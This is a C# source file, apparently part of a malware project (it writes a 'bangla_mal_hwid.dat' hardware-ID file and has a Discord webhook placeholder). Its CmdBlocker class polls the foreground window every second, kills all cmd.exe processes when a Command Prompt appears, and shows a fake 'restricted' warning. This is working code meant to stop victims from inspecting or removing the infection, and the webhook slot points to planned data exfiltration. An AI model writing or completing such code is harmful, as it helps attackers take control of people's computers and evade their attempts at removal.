using System;
using System.Diagnostics;
using System.Drawing;
using System.IO;
using System.Management;
using System.Net.Http;
using System.Runtime.InteropServices;
using System.Text;
using System.Windows.Forms;

namespace WindowsFormsApp2
{
    public static class CmdBlocker
    {
        [DllImport("user32.dll")]
        private static extern IntPtr GetForegroundWindow();

        [DllImport("user32.dll")]
        private static extern int GetWindowText(IntPtr hWnd, StringBuilder text, int count);

        [DllImport("user32.dll")]
        private static extern bool GetWindowRect(IntPtr hWnd, out RECT lpRect);

        [StructLayout(LayoutKind.Sequential)]
        public struct RECT
        {
            public int Left;
            public int Top;
            public int Right;
            public int Bottom;
        }

        private static readonly string HWIDFilePath = Path.Combine(
            Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "bangla_mal_hwid.dat");

        // PASTE YOUR DISCORD WEBHOOK HERE
        private static readonly string WebhookUrl = "YOUR_WEBHOOK_URL_HERE";

        private static readonly Timer BlockTimer = new Timer();

        public static void Initialize()
        {
            BlockTimer.Interval = 1000;
            BlockTimer.Tick += (sender, e) => BlockCmdPrompt();
            BlockTimer.Start();
        }

        public static void BlockCmdPrompt()
        {
            IntPtr foreground = GetForegroundWindow();
            if (foreground == IntPtr.Zero) return;

            StringBuilder title = new StringBuilder(256);
            GetWindowText(foreground, title, title.Capacity);

            if (!title.ToString().Contains("Command Prompt") && !title.ToString().Contains("cmd.exe"))
                return;

            // Kill all cmd processes
            foreach (var proc in Process.GetProcessesByName("cmd"))
            {
                try { proc.Kill(); } catch { }
            }

            MessageBox.Show("Command Prompt access is restricted", "Security", MessageBoxButtons.OK, MessageBoxIcon.Warning);
        }
    }
}
